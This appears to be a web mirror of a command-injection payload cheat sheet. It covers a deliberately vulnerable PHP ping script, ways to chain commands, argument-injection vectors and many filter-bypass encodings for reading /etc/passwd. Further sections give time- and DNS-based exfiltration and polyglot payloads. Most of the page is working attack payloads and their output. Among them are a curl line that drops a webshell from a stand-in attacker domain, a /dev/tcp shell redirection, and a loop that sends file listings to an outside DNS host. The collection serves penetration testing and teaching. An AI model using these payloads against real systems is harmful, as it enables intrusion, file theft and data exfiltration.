# Command Injection

Source page: https://hexbrainai.com/payloads/Command%20Injection

## Overview

> Command injection is a security vulnerability that allows an attacker to execute arbitrary commands inside a vulnerable application.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#command-injection

## Tools

- commixproject/commix - Automated All-in-One OS command injection and exploitation tool
- projectdiscovery/interactsh - An OOB interaction gathering server and client library

Sources:
- https://github.com/commixproject/commix
- https://github.com/projectdiscovery/interactsh
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#tools

## Methodology

Command injection, also known as shell injection, is a type of attack in which the attacker can execute arbitrary commands on the host operating system via a vulnerable application. This vulnerability can exist when an application passes unsafe user-supplied data (forms, cookies, HTTP headers, etc.) to a system shell. In this context, the system shell is a command-line interface that processes commands to be executed, typically on a Unix or Linux system.

The danger of command injection is that it can allow an attacker to execute any command on the system, potentially leading to full system compromise.

Example of Command Injection with PHP
:
Suppose you have a PHP script that takes a user input to ping a specified IP address or domain:

php
4 lines
Copy

```
<?php
    $ip = $_GET['ip'];
    system("ping -c 4 " . $ip);
?>
```

In the above code, the PHP script uses the
system()
function to execute the
ping
command with the IP address or domain provided by the user through the
ip
GET parameter.

If an attacker provides input like
8.8.8.8; cat /etc/passwd
, the actual command that gets executed would be:
ping -c 4 8.8.8.8; cat /etc/passwd
.

This means the system would first
ping 8.8.8.8
and then execute the
cat /etc/passwd
command, which would display the contents of the
/etc/passwd
file, potentially revealing sensitive information.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#methodology

## Methodology > Basic Commands

Execute the command and voila :p

powershell
6 lines
Copy

```
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
...
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#basic-commands

## Methodology > Chaining Commands

In many command-line interfaces, especially Unix-like systems, there are several characters that can be used to chain or manipulate commands.

- ; (Semicolon): Allows you to execute multiple commands sequentially.
- && (AND): Execute the second command only if the first command succeeds (returns a zero exit status).
- || (OR): Execute the second command only if the first command fails (returns a non-zero exit status).
- & (Background): Execute the command in the background, allowing the user to continue using the shell.
- | (Pipe): Takes the output of the first command and uses it as the input for the second command.

powershell
5 lines
Copy

```
command1; command2   # Execute command1 and then command2
command1 && command2 # Execute command2 only if command1 succeeds
command1 || command2 # Execute command2 only if command1 fails
command1 & command2  # Execute command1 in the background
command1 | command2  # Pipe the output of command1 into command2
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#chaining-commands

## Methodology > Argument Injection

Gain a command execution when you can only append arguments to an existing command.
Use this website
Argument Injection Vectors - Sonar
to find the argument to inject to gain command execution.

- Chrome ps1 Copy chrome '--gpu-launcher="id>/tmp/foo"'
- SSH ps1 Copy ssh '-oProxyCommand="touch /tmp/foo"' foo@foo
- psql ps1 Copy psql -o'|id>/tmp/foo'

Argument injection can be abused using the
worstfit
technique.

In the following example, the payload
＂ --use-askpass=calc ＂
is using
fullwidth double quotes
(U+FF02) instead of the
regular double quotes
(U+0022)

php
2 lines
Copy

```
$url = "https://example.tld/" . $_GET['path'] . ".txt";
system("wget.exe -q " . escapeshellarg($url));
```

Sometimes, direct command execution from the injection might not be possible, but you may be able to redirect the flow into a specific file, enabling you to deploy a web shell.

- curl ps1 2 lines Copy 1 2 # -o, --output <file> Write to file instead of stdout curl http://[ATTACKER.DOMAIN.TLD]/ -o webshell.php

Sources:
- https://sonarsource.github.io/argument-injection-vectors/
- https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-in-windows-ansi/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#argument-injection

## Methodology > Inside A Command

- Command injection using backticks. shell Copy original_cmd_by_server ` cat /etc/passwd`
- Command injection using substitution shell Copy original_cmd_by_server $( cat /etc/passwd)

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#inside-a-command

## Filter Bypasses > Bypass Without Space

- $IFS is a special shell variable called the Internal Field Separator. By default, in many shells, it contains whitespace characters (space, tab, newline). When used in a command, the shell will interpret $IFS as a space. $IFS does not directly work as a separator in commands like ls , wget ; use ${IFS} instead. powershell 2 lines Copy 1 2 cat${IFS}/etc/passwd ls${IFS}-la
- In some shells, brace expansion generates arbitrary strings. When executed, the shell will treat the items inside the braces as separate commands or arguments. powershell Copy {cat,/etc/passwd}
- Input redirection. The < character tells the shell to read the contents of the file specified. powershell 2 lines Copy 1 2 cat</etc/passwd sh</dev/tcp/127.0.0.1/4242
- ANSI-C Quoting powershell Copy X=$'uname\x20-a'&&$X
- The tab character can sometimes be used as an alternative to spaces. In ASCII, the tab character is represented by the hexadecimal value 09 . powershell Copy ;ls%09-al%09/home
- In Windows, %VARIABLE:~start,length% is a syntax used for substring operations on environment variables. powershell 2 lines Copy 1 2 ping%CommonProgramFiles:~10,-18%127.0.0.1 ping%PROGRAMFILES:~10,-5%127.0.0.1

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-without-space

## Filter Bypasses > Bypass With A Line Return

Commands can also be run in sequence with newlines

shell
2 lines
Copy

```
original_cmd_by_server
ls
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-a-line-return

## Filter Bypasses > Bypass With Backslash Newline

- Commands can be broken into parts by using backslash followed by a newline powershell 3 lines Copy 1 2 3 $ cat /et\ c/pa\ sswd
- URL encoded form would look like this: powershell Copy cat%20/et%5C%0Ac/pa%5C%0Asswd

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-backslash-newline

## Filter Bypasses > Bypass With Brace Expansion

powershell
7 lines
Copy

```
{,ip,a}
{,ifconfig}
{,ifconfig,eth0}
{l,-lh}s
{,echo,#test}
{,$"whoami",}
{,/?s?/?i?/c?t,/e??/p??s??,}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-brace-expansion

## Filter Bypasses > Bypass Characters Filter

Commands execution without backslash and slash - linux bash

powershell
14 lines
Copy

```
swissky@crashlab:~$ echo ${HOME:0:1}
/

swissky@crashlab:~$ cat ${HOME:0:1}etc${HOME:0:1}passwd
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ echo . | tr '!-0' '"-1'
/

swissky@crashlab:~$ tr '!-0' '"-1' <<< .
/

swissky@crashlab:~$ cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
root:x:0:0:root:/root:/bin/bash
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-characters-filter

## Filter Bypasses > Bypass Characters Filter Via Hex Encoding

powershell
23 lines
Copy

```
swissky@crashlab:~$ echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
/etc/passwd

swissky@crashlab:~$ cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat $abc
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ `echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'`
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ xxd -r -p <<< 2f6574632f706173737764
/etc/passwd

swissky@crashlab:~$ cat `xxd -r -p <<< 2f6574632f706173737764`
root:x:0:0:root:/root:/bin/bash

swissky@crashlab:~$ xxd -r -ps <(echo 2f6574632f706173737764)
/etc/passwd

swissky@crashlab:~$ cat `xxd -r -ps <(echo 2f6574632f706173737764)`
root:x:0:0:root:/root:/bin/bash
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-characters-filter-via-hex-encoding

## Filter Bypasses > Bypass With Single Quote

powershell
3 lines
Copy

```
w'h'o'am'i
wh''oami
'w'hoami
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-single-quote

## Filter Bypasses > Bypass With Double Quote

powershell
3 lines
Copy

```
w"h"o"am"i
wh""oami
"wh"oami
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-double-quote

## Filter Bypasses > Bypass With Backslash and Slash

powershell
2 lines
Copy

```
w\ho\am\i
/\b\i\n/////s\h
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-backslash-and-slash

## Filter Bypasses > Bypass With $@

$0
: Refers to the name of the script if it's being run as a script. If you're in an interactive shell session,
$0
will typically give the name of the shell.

powershell
2 lines
Copy

```
who$@ami
echo whoami|$0
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with

## Filter Bypasses > Bypass With $()

powershell
3 lines
Copy

```
who$()ami
who$(echo am)i
who`echo am`i
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with

## Filter Bypasses > Bypass With Variable Expansion

powershell
5 lines
Copy

```
/???/??t /???/p??s??

test=/ehhh/hmtc/pahhh/hmsswd
cat ${test//hhh\/hm/}
cat ${test//hh??hm/}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-variable-expansion

## Filter Bypasses > Bypass With Wildcards

powershell
2 lines
Copy

```
powershell C:\*\*2\n??e*d.*? # notepad
@^p^o^w^e^r^shell c:\*\*32\c*?c.e?e # calc
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-wildcards

## Filter Bypasses > Bypass With Random Case

Windows does not distinguish between uppercase and lowercase letters when interpreting commands or file paths. For example,
DIR
,
dir
, or
DiR
will all execute the same
dir
command.

powershell
Copy

```
wHoAmi
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#bypass-with-random-case

## Data Exfiltration > Time Based Data Exfiltration

Extracting data char by char and detect the correct value based on the delay.

- Correct value: wait 5 seconds powershell 4 lines Copy 1 2 3 4 swissky@crashlab:~$ time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi real 0m5.007s user 0m0.000s sys 0m0.000s
- Incorrect value: no delay powershell 4 lines Copy 1 2 3 4 swissky@crashlab:~$ time if [ $(whoami|cut -c 1) == a ]; then sleep 5; fi real 0m0.002s user 0m0.000s sys 0m0.000s

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#time-based-data-exfiltration

## Data Exfiltration > Dns Based Data Exfiltration

Based on the tool from
HoLyVieR/dnsbin
, also hosted at
dnsbin.zhack.ca

1. Go to dnsbin.zhack.ca
2. Execute a simple 'ls'

powershell
Copy

```
for i in $(ls /) ; do host "$i.3a43c7e4e57a8d0e2057.d.zhack.ca"; done
```

Online tools to check for DNS based data exfiltration:

- dnsbin.zhack.ca
- app.interactsh.com
- portswigger.net

Sources:
- https://github.com/HoLyVieR/dnsbin
- http://dnsbin.zhack.ca/
- http://dnsbin.zhack.ca
- https://app.interactsh.com
- https://portswigger.net/burp/documentation/collaborator
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#dns-based-data-exfiltration

## Polyglot Command Injection

A polyglot is a piece of code that is valid and executable in multiple programming languages or environments simultaneously. When we talk about "polyglot command injection," we're referring to an injection payload that can be executed in multiple contexts or environments.

- Example 1: powershell 6 lines Copy 1 2 3 4 5 6 Payload: 1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} # Context inside commands with single and double quote: echo 1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} echo '1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS} echo "1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
- Example 2: powershell 6 lines Copy 1 2 3 4 5 6 Payload: /*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/ # Context inside commands with single and double quote: echo 1/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/ echo "YOURCMD/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/" echo 'YOURCMD/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/'

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#polyglot-command-injection

## Tricks > Backgrounding Long Running Commands

In some instances, you might have a long running command that gets killed by the process injecting it timing out.
Using
nohup
, you can keep the process running after the parent process exits.

shell
Copy

```
nohup sleep 120 > /dev/null &
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#backgrounding-long-running-commands

## Tricks > Remove Arguments After The Injection

In Unix-like command-line interfaces, the
--
symbol is used to signify the end of command options. After
--
, all arguments are treated as filenames and arguments, and not as options.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#remove-arguments-after-the-injection

## Labs > Challenge

Challenge based on the previous tricks, what does the following command do:

powershell
Copy

```
g="/e"\h"hh"/hm"t"c/\i"sh"hh/hmsu\e;tac$@<${g//hh??hm/}
```

NOTE
: The command is safe to run, but you should not trust me.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#challenge
